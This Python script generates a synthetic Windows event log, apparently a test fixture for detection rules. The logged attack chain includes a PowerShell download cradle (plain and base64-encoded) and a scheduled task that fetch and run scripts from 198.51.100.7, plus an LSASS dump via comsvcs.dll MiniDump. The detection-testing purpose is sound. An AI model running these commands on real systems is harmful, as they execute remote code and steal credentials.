"""Regenerate samples/windows_events.xml: a synthetic attack in wevtutil XML format.

Story: brute force against Administrator from 10.0.0.66 -> success -> PsExec
service -> encoded PowerShell download cradle -> LSASS dump -> backdoor
account added to Administrators -> scheduled task -> Security log cleared.
All addresses are private or reserved documentation ranges.
"""

import base64
from pathlib import Path
from xml.sax.saxutils import escape

NS = "http://schemas.microsoft.com/win/2004/08/events/event"
_record = 0


def ev(eid, time, data, channel="Security", provider="Microsoft-Windows-Security-Auditing",
       host="WS01.lab.local", userdata=None):
    global _record
    _record += 1
    body = userdata or ""
    if data is not None:
        body = "<EventData>" + "".join(f'<Data Name="{k}">{escape(v)}</Data>' for k, v in data.items()) + "</EventData>"
    return (f'<Event xmlns="{NS}"><System><Provider Name="{provider}"/><EventID>{eid}</EventID>'
            f'<TimeCreated SystemTime="2026-10-01T{time}.1234567Z"/><EventRecordID>{_record}</EventRecordID>'
            f'<Channel>{channel}</Channel><Computer>{host}</Computer></System>{body}</Event>')


def build() -> list[str]:
    out = []
    # Normal activity
    out.append(ev(4624, "07:55:10", {"TargetUserName": "alice", "LogonType": "2", "IpAddress": "-", "WorkstationName": "WS01"}))
    out.append(ev(4624, "07:55:12", {"TargetUserName": "WS01$", "LogonType": "3", "IpAddress": "10.0.0.2"}))

    # Brute force against the local Administrator, then a successful logon
    for i in range(9):
        out.append(ev(4625, f"09:30:{10 + i * 4:02d}", {
            "TargetUserName": "Administrator", "LogonType": "3", "IpAddress": "10.0.0.66",
            "WorkstationName": "KALI", "Status": "0xc000006d", "SubStatus": "0xc000006a"}))
    out.append(ev(4624, "09:31:02", {"TargetUserName": "Administrator", "LogonType": "3",
                                     "IpAddress": "10.0.0.66", "WorkstationName": "KALI"}))

    # PsExec-style remote service
    out.append(ev(7045, "09:31:05", {
        "ServiceName": "PSEXESVC", "ImagePath": r"%SystemRoot%\PSEXESVC.exe", "ServiceType": "user mode service",
        "StartType": "demand start", "AccountName": "LocalSystem"},
        channel="System", provider="Service Control Manager"))

    # Encoded PowerShell download cradle, seen as a process and as a script block
    cradle = "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.7/a.ps1')"
    encoded = base64.b64encode(cradle.encode("utf-16-le")).decode()
    out.append(ev(4688, "09:31:20", {
        "SubjectUserName": "Administrator",
        "NewProcessName": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        "CommandLine": f"powershell.exe -nop -w hidden -enc {encoded}",
        "ParentProcessName": r"C:\Windows\PSEXESVC.exe"}))
    out.append(ev(4104, "09:31:21", {"MessageNumber": "1", "MessageTotal": "1", "ScriptBlockText": cradle},
                  channel="Microsoft-Windows-PowerShell/Operational", provider="Microsoft-Windows-PowerShell"))

    # LSASS dump with a built-in DLL, caught by Sysmon
    out.append(ev(1, "09:32:40", {
        "Image": r"C:\Windows\System32\rundll32.exe", "User": r"LAB\Administrator",
        "CommandLine": r"rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 624 C:\Users\Public\l.dmp full",
        "ParentImage": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"},
        channel="Microsoft-Windows-Sysmon/Operational", provider="Microsoft-Windows-Sysmon"))

    # Persistence
    out.append(ev(4720, "09:34:00", {"TargetUserName": "svc_backup", "SubjectUserName": "Administrator"}))
    out.append(ev(4732, "09:34:05", {"MemberName": "-", "MemberSid": "S-1-5-21-1111-2222-3333-1005",
                                     "TargetUserName": "Administrators", "TargetDomainName": "Builtin",
                                     "TargetSid": "S-1-5-32-544", "SubjectUserName": "Administrator"}))
    out.append(ev(4698, "09:35:10", {
        "SubjectUserName": "Administrator", "TaskName": r"\Microsoft\Windows\UpdateCheck",
        "TaskContent": "<Task><Actions><Exec><Command>powershell.exe</Command>"
                       "<Arguments>-w hidden -c IEX (iwr http://198.51.100.7/b.ps1)</Arguments></Exec></Actions></Task>"}))

    # Anti-forensics: 1102 keeps its details in UserData, not EventData
    out.append(ev(1102, "09:40:00", None, provider="Microsoft-Windows-Eventlog", userdata=(
        '<UserData><LogFileCleared xmlns="http://manifests.microsoft.com/win/2004/08/windows/eventlog">'
        "<SubjectUserName>Administrator</SubjectUserName><SubjectDomainName>LAB</SubjectDomainName>"
        "</LogFileCleared></UserData>")))

    # Benign noise the rules should ignore or rate low
    out.append(ev(4688, "10:05:00", {
        "SubjectUserName": "alice",
        "NewProcessName": r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE",
        "CommandLine": r'"WINWORD.EXE" /n C:\Users\alice\Documents\report.docx'}))
    out.append(ev(7045, "10:10:00", {
        "ServiceName": "GoogleUpdater",
        "ImagePath": r'"C:\Program Files (x86)\Google\GoogleUpdater\updater.exe" --system --windows-service',
        "StartType": "auto start", "AccountName": "LocalSystem"},
        channel="System", provider="Service Control Manager"))
    return out


if __name__ == "__main__":
    target = Path(__file__).with_name("windows_events.xml")
    events = build()
    target.write_text("\n".join(events) + "\n", encoding="utf-8", newline="\n")
    print(f"Wrote {len(events)} events to {target}")
